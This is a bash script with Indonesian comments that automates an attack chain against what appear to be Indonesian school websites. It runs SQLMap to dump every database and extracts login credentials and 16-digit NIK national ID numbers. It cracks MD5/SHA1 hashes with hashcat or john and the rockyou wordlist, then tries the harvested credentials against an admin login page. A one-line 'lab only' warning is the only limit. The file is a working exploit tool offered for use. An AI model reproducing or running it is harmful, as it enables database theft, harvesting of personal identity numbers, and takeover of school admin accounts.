#!/bin/bash

# ========================================================
#   LAB SCH.ID ULTIMATE - AUTO DUMP, EXTRACT NIK, & LOGIN
# ========================================================

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

clear
echo -e "${CYAN}====================================================${NC}"
echo -e "${CYAN}   🧪 LAB SCH.ID ULTIMATE - DUMP & AUTO LOGIN       ${NC}"
echo -e "${CYAN}====================================================${NC}"
echo -e "${YELLOW}⚠️  PASTIKAN TARGET ADALAH LOCALHOST / IP LAB!${NC}"
echo ""

# 1. INPUT TARGET
read -p "URL Target (misal: http://lab.sch.id/siswa.php?id=1): " TARGET_URL
if [ -z "$TARGET_URL" ]; then echo -e "${RED}❌ URL kosong!${NC}"; exit 1; fi

echo ""
echo "Metode Request:"
echo "1) GET"
echo "2) POST"
read -p "Pilih (1/2): " METHOD

EXTRA_ARGS=""
if [ "$METHOD" == "2" ]; then
    read -p "Data POST (contoh: nis=123&submit=Cari): " POST_DATA
    EXTRA_ARGS="--data=\"$POST_DATA\""
fi

# 2. SETUP FOLDER & WORDLIST
OUTPUT_DIR="./lab_sch_$(date +%s)"
mkdir -p "$OUTPUT_DIR"
CREDS_FILE="$OUTPUT_DIR/creds.txt"
NIK_FILE="$OUTPUT_DIR/nik.txt"
> "$CREDS_FILE"; > "$NIK_FILE"

WORDLIST=""
for WL in "/usr/share/wordlists/rockyou.txt" "/usr/share/seclists/Passwords/rockyou.txt" "./rockyou.txt"; do
    if [ -f "$WL" ]; then WORDLIST="$WL"; break; fi
done

# 3. JALANKAN SQLMAP (Dump Semua)
echo -e "\n${YELLOW}[*] Menjalankan SQLMap (Dump All)...${NC}"
eval sqlmap -u "\"$TARGET_URL\"" $EXTRA_ARGS --batch --level=3 --risk=2 --dump-all --exclude-sysdbs --threads=10 --random-agent --output-dir="\"$OUTPUT_DIR\"" --flush-session

# 4. EKSTRAKSI DATA (Username, Password, NIK)
echo -e "\n${CYAN}====================================================${NC}"
echo -e "${CYAN}   🔍 EKSTRAKSI DATA (KREDENSIAL & NIK)             ${NC}"
echo -e "${CYAN}====================================================${NC}"

for FILE in $(find "$OUTPUT_DIR" -type f -name "*.csv"); do
    HEADER=$(head -n 1 "$FILE")
    
    # A. Cari Kredensial Login
    if echo "$HEADER" | grep -qiE "username|user|email|nis" && echo "$HEADER" | grep -qiE "password|pass|pwd"; then
        awk -F',' 'NR>1 {gsub(/"/,"",$1); gsub(/"/,"",$2); if($1!="" && $2!="") print $1 ":" $2}' "$FILE" >> "$CREDS_FILE"
    fi

    # B. Cari Data NIK (16 Digit Angka)
    if echo "$HEADER" | grep -qiE "nik|nisn|no_ktp|identitas"; then
        echo -e "${YELLOW}📁 File NIK ditemukan: $(basename "$FILE")${NC}"
        # Ambil semua data yang mengandung angka 16 digit
        grep -oE '\b[0-9]{16}\b' "$FILE" >> "$NIK_FILE"
    fi
done

# Tampilkan NIK
if [ -s "$NIK_FILE" ]; then
    echo -e "\n${GREEN}✅ NIK / NISN yang ditemukan:${NC}"
    sort -u "$NIK_FILE" | head -n 50 | while read NIK; do echo -e "  🆔 $NIK"; done
    echo -e "  ... (Total: $(sort -u "$NIK_FILE" | wc -l) NIK unik)"
else
    echo -e "\n${YELLOW}⚠️ Tidak ada NIK 16 digit yang terdeteksi otomatis.${NC}"
fi

# Tampilkan & Crack Kredensial
echo -e "\n${GREEN}✅ Kredensial ditemukan:${NC}"
if [ -s "$CREDS_FILE" ]; then
    sort -u "$CREDS_FILE" | while IFS=: read -r USER PASS; do
        PASS_CLEAN=$(echo "$PASS" | tr -d '[:space:]')
        
        # Deteksi Hash
        HASH_TYPE=""
        echo "$PASS_CLEAN" | grep -qiE "^[a-f0-9]{32}$" && HASH_TYPE="MD5"
        echo "$PASS_CLEAN" | grep -qiE "^[a-f0-9]{40}$" && HASH_TYPE="SHA1"
        
        if [ -z "$HASH_TYPE" ]; then
            echo -e "  👤 $USER : 🔑 ${GREEN}$PASS${NC} (Plaintext)"
        else
            echo -e "  👤 $USER : 🔒 ${YELLOW}$PASS${NC} (Hash: $HASH_TYPE)"
            if [ -n "$WORDLIST" ]; then
                CRACKED=""
                if command -v hashcat &>/dev/null; then
                    MODE=0; [ "$HASH_TYPE" == "SHA1" ] && MODE=100
                    CRACKED=$(echo "$PASS_CLEAN" | hashcat -m $MODE -a 0 --quiet --potfile-disable - "$WORDLIST" 2>/dev/null)
                fi
                if [ -z "$CRACKED" ] && command -v john &>/dev/null; then
                    echo "$PASS_CLEAN" > /tmp/h.tmp
                    FORMAT="raw-md5"; [ "$HASH_TYPE" == "SHA1" ] && FORMAT="raw-sha1"
                    john --wordlist="$WORDLIST" --format=$FORMAT /tmp/h.tmp &>/dev/null
                    CRACKED=$(john --show --format=$FORMAT /tmp/h.tmp 2>/dev/null | cut -d: -f2)
                    rm -f /tmp/h.tmp
                fi
                [ -n "$CRACKED" ] && echo -e "     ✅ CRACKED: ${GREEN}$CRACKED${NC}" || echo -e "     ❌ Gagal crack"
            fi
        fi
    done
else
    echo -e "  ${YELLOW}⚠️ Tidak ada data username:password yang terdeteksi.${NC}"
fi

# 5. AUTO LOGIN KE DASHBOARD ADMIN (CREDENTIAL STUFFING)
echo ""
echo -e "${CYAN}====================================================${NC}"
echo -e "${CYAN}   🔓 AUTO LOGIN KE DASHBOARD ADMIN                  ${NC}"
echo -e "${CYAN}====================================================${NC}"
read -p "URL Login Admin (contoh: http://lab.sch.id/admin/login.php): " LOGIN_URL

if [ -n "$LOGIN_URL" ] && [ -s "$CREDS_FILE" ]; then
    read -p "Field Username (contoh: username): " FIELD_USER
    read -p "Field Password (contoh: password): " FIELD_PASS
    
    echo -e "\n${YELLOW}[*] Mencoba login otomatis...${NC}"
    
    LOGIN_SUCCESS=0
    sort -u "$CREDS_FILE" | while IFS=: read -r USER PASS; do
        # Kirim request POST untuk coba login
        RESPONSE=$(curl -s -L -c /tmp/cookie.txt -d "$FIELD_USER=$USER&$FIELD_PASS=$PASS" "$LOGIN_URL")
        
        # Deteksi sukses (bisa disesuaikan dengan teks di halaman dashboard lab kamu)
        if echo "$RESPONSE" | grep -qiE "dashboard|logout|welcome|selamat datang|berhasil login"; then
            echo -e "  ✅ ${GREEN}BERHASIL LOGIN!${NC} User: $USER | Pass: $PASS"
            LOGIN_SUCCESS=1
            break
        else
            echo -e "  ❌ Gagal: $USER"
        fi
    done
    
    if [ "$LOGIN_SUCCESS" -eq 0 ]; then
        echo -e "\n${RED}❌ Tidak ada kredensial yang berhasil login.${NC}"
    fi
else
    echo -e "${YELLOW}⏭️  Login otomatis dilewati.${NC}"
fi

echo ""
echo -e "${GREEN}✅ Selesai! Cek folder: $OUTPUT_DIR${NC}"
